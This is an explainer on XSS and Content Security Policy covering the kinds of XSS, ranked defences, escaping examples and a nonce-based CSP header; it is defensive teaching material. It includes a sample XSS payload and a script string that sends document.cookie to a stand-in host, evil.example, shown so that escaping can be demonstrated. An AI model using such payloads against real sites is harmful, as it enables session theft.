# Cross-Site Scripting (XSS) and Content Security Policy (CSP)

**Date:** 2026-12-19 · **Category:** Cybersecurity

## What it is
**XSS** happens when an attacker gets their own JavaScript to run inside your web
page, in other users' browsers. It usually comes from inserting untrusted text
(a comment, a username, a URL parameter) into HTML without escaping it.
**CSP** is an HTTP response header that tells the browser which scripts and other
resources it may load, so injected scripts are blocked even if one slips through.

## Why it matters
Script running on your page acts as the logged-in user: it can read what the page
shows, call your APIs with the user's session, change the page to phish for
passwords, or steal tokens kept in `localStorage`. XSS has been one of the most
common web vulnerabilities for years.

## Key points
Three flavours:
- **Stored**: the payload is saved (e.g. in a comment) and served to every visitor.
- **Reflected**: the payload is in a link (`?q=<script>...`) and echoed back.
- **DOM-based**: frontend JS takes data (e.g. `location.hash`) and writes it into the
  page with `innerHTML`, without the server being involved.

Defences, in order of importance:
1. **Output encoding**: escape `< > & " '` for the context you write into. Template
   engines (Jinja2, React JSX, Django templates) do this by default, so don't
   switch it off (`|safe`, `dangerouslySetInnerHTML`, `v-html`) for user data.
2. **Use safe DOM APIs**: `textContent` instead of `innerHTML`.
3. **Sanitize** when you really must allow HTML (rich text) with a maintained
   library such as DOMPurify, never a home-made regex.
4. **CSP** as a second layer, so injected inline scripts don't run.
5. **HttpOnly cookies** for sessions, so scripts can't read them.

## Example: the bug and the fixes
```html
<!-- Vulnerable: attacker sets name to  <img src=x onerror="alert(document.cookie)"> -->
<div id="greeting"></div>
<script>
  const name = new URLSearchParams(location.search).get("name");
  document.getElementById("greeting").innerHTML = "Hello " + name;   // runs the payload
  // Fix: treat input as text, never as HTML
  document.getElementById("greeting").textContent = "Hello " + name;
</script>
```
Escaping on the server side in Python:
```python
from html import escape
comment = '<script>fetch("https://evil.example/?c=" + document.cookie)</script>'
print(f"<p>{escape(comment)}</p>")
# <p>&lt;script&gt;fetch(&quot;https://evil.example/?c=&quot; + document.cookie)&lt;/script&gt;</p>
```
A strict CSP header that only allows scripts carrying a per-response random nonce:
```
Content-Security-Policy: default-src 'self'; script-src 'nonce-R4nd0mV4lue' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```
```html
<script nonce="R4nd0mV4lue" src="/app.js"></script>  <!-- allowed -->
<script>alert(1)</script>                             <!-- blocked: no nonce -->
```
Generate a new nonce for every response. Roll out with
`Content-Security-Policy-Report-Only` first to see what would break.

## Takeaway
Never put untrusted data into HTML as markup. Let your template engine escape it,
use `textContent`, sanitize real HTML with a proper library, and add a nonce-based
CSP so that one missed spot doesn't become a full account takeover.
